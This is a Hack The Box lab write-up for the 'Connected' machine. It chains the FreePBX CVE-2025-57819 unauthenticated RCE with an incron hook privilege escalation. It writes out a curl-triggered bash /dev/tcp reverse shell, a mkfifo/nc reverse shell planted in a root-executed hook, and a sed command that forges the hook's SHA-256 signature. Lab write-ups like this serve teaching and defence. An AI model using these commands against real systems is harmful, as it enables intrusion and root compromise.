---
layout: post
title: Hack The Box - Connected
description: Hack The Box Connected writeup covering FreePBX CVE-2025-57819 RCE and incron sysadmin_manager privilege escalation.
date: 2026-12-12
categories:
  - writeup
  - hackthebox
tags:
  - hackthebox
  - linux
  - freepbx
  - cve-2025-57819
  - rce
  - incron
  - privilege-escalation
image: /assets/img/htb-connected/connected_banner.png
author: rafidghanim
toc: true
featured: true
---

![](/assets/img/htb-connected/solved.png)

# Connected

**Date:** 12<sup>th</sup> December 2026  
**Difficulty:** `Easy`

## Flags

| Type | Flag |
|---|---|
| User | `HTB{redacted}` |
| Root | `HTB{redacted}` |

The original flags are redacted.

---

# Enumeration

## Port Scanning

I started by running an Nmap scan against `connected.htb` to identify open ports and running services.

```sh
nmap -sC -sV -sS -p- connected.htb > nmap.scan
```

```sh
Starting Nmap 7.92 ( https://nmap.org ) at 2026-06-07 07:04 WIB
Nmap scan report for connected.htb (10.129.8.50)
Host is up (0.24s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| http-title: 404 Not Found
|_Requested resource was config.php
| http-robots.txt: 1 disallowed entry
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| http-title: 404 Not Found
|_Requested resource was config.php
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_ssl-date: TLS randomness does not represent time
```

The scan revealed three open ports:

| Port | Service | Version |
|---|---|---|
| `22/tcp` | SSH | OpenSSH 7.4 |
| `80/tcp` | HTTP | Apache httpd 2.4.6 (CentOS / PHP 7.4.16) |
| `443/tcp` | HTTPS | Apache httpd 2.4.6 (CentOS / PHP 7.4.16) |

---

## Service Enumeration

Navigating to `http://connected.htb/` revealed a **FreePBX 16.0.40.7** deployment.

![](/assets/img/htb-connected/freepbx_version.png)

Researching this version online showed that it is vulnerable to **CVE-2025-57819**, an unauthenticated authentication bypass and SQL injection chain leading to remote code execution (RCE).

![](/assets/img/htb-connected/cve_2025_57819_search_1.png)

![](/assets/img/htb-connected/cve_2025_57819_search_2.png)

I located a public proof-of-concept exploit repository from watchTowr Labs on GitHub:

![](/assets/img/htb-connected/github_cve_2025_57819_poc.png)

- <https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819>

Running the PoC against `http://connected.htb/` confirmed the vulnerability and deployed an accessible PHP web shell:

```sh
[+] FreePBX CVE-2025-57819 Detection Artifact Generator started
[+] Sending exploit request
[+] Waiting 2 minutes for DAG script to be created
[+] VULNERABLE - webshell found: http://connected.htb/this-is-an-ioc-not-actually-watchTowr-gmatr4cfrm.php?cmd=hostname
[+] Cleaning.sh malicious cron_job - please confirm manually that there is no malicious entries in asterisk.cron_jobs table
```

---

# Foothold

## Initial Access as `asterisk`

With remote command execution confirmed via the web shell, I started a Netcat listener on `10.10.14.93:2224` and triggered a Bash reverse shell.

```sh
nc -nvlp 2224
```

```sh
curl -G --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.10.14.93/2224 0>&1'" \
  http://connected.htb/this-is-an-ioc-not-actually-watchTowr-gmatr4cfrm.php
```

This returned an interactive shell as `asterisk`:

```sh
listening on [any] 2224 ...
connect to [10.10.14.93] from (UNKNOWN) [10.129.212.155]
bash: no job control in this shell
[asterisk@connected ~]$
```

![](/assets/img/htb-connected/reverse_shell_asterisk.png)

From `/home/asterisk`, I retrieved the user flag:

```sh
[asterisk@connected asterisk]$ cat user.txt
HTB{redacted}
```

---

# Privilege Escalation

## Internal Enumeration

I transferred `linpeas.sh` to the target using a temporary Python HTTP server on `10.10.14.93:9999`.

```sh
python3 -m http.server 9999
```

```sh
[asterisk@connected html]$ wget 10.10.14.93:9999/linpeas.sh
```

![](/assets/img/htb-connected/linpeas_transfer.png)

`linpeas` highlighted `incron` rules configured to execute `/usr/bin/sysadmin_manager` as `root` whenever file events occur inside `/var/spool/asterisk/incron`:

![](/assets/img/htb-connected/linpeas_incron.png)

```txt
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

## Bypassing `sysadmin_manager` Integrity Check

Inspecting `/usr/bin/sysadmin_manager` and `/var/www/html/admin/modules/ucp/hooks/` showed that triggering `ucp.logrotate` causes `sysadmin_manager` to verify the SHA-256 hash of `/var/www/html/admin/modules/ucp/hooks/logrotate` against `/var/www/html/admin/modules/ucp/module.sig` before executing `logrotate` as `root`.

![](/assets/img/htb-connected/sysadmin_manager_inspect.png)

```sh
ls -la /var/www/html/admin/modules/ucp/hooks/
total 8
drwxr-xr-x.  2 asterisk asterisk   23 Nov 30  2025 .
drwxrwxr-x. 10 asterisk asterisk 4096 Nov 30  2025 ..
-rwxr-xr-x.  1 asterisk asterisk  473 Nov  2  2023 logrotate
```

Because both `hooks/logrotate` and `module.sig` are owned by `asterisk`, we can replace `logrotate` with a reverse shell payload and update its SHA-256 digest in `module.sig` to pass verification.

## Root Shell

I wrote a reverse shell payload targeting `10.10.14.93:2422` into `/var/www/html/admin/modules/ucp/hooks/logrotate` and updated `module.sig` with the new SHA-256 hash:

```sh
cat > /var/www/html/admin/modules/ucp/hooks/logrotate << 'EOF'
#!/bin/bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.14.93 2422 >/tmp/f
EOF

NEW_HASH=$(sha256sum /var/www/html/admin/modules/ucp/hooks/logrotate | awk '{print $1}')
sed -i "s/hooks\/logrotate = .*/hooks\/logrotate = $NEW_HASH/" /var/www/html/admin/modules/ucp/module.sig
```

Next, I started a listener on port `2422` and triggered `incron`:

```sh
nc -lvnp 2422
```

```sh
touch /var/spool/asterisk/incron/ucp.logrotate
```

This executed `logrotate` as `root` and returned a root shell:

```sh
❯ nc -lvnp 2422
Ncat: Version 7.92 ( https://nmap.org/ncat )
Ncat: Listening on :::2422
Ncat: Listening on 0.0.0.0:2422
Ncat: Connection from 10.129.212.155.
Ncat: Connection from 10.129.212.155:51154.
bash: no job control in this shell
...
[root@connected /]# id
uid=0(root) gid=0(root) groups=0(root)
```

Finally, I read the root flag:

```sh
[root@connected /]# cat /root/root.txt
HTB{redacted}
```

---

# Conclusion

**Connected** chains an unauthenticated FreePBX RCE (`CVE-2025-57819`) with a local integrity-check bypass in `incron`-triggered `sysadmin_manager` hooks:

1. **Patch Management:** Exposed management interfaces like FreePBX must be kept patched against unauthenticated SQLi/auth-bypass vulnerabilities (`CVE-2025-57819`).
2. **Integrity Verification Boundaries:** Verifying script hashes against `module.sig` provides no security boundary when the same service account (`asterisk`) can write to both the hook script and the signature manifest.
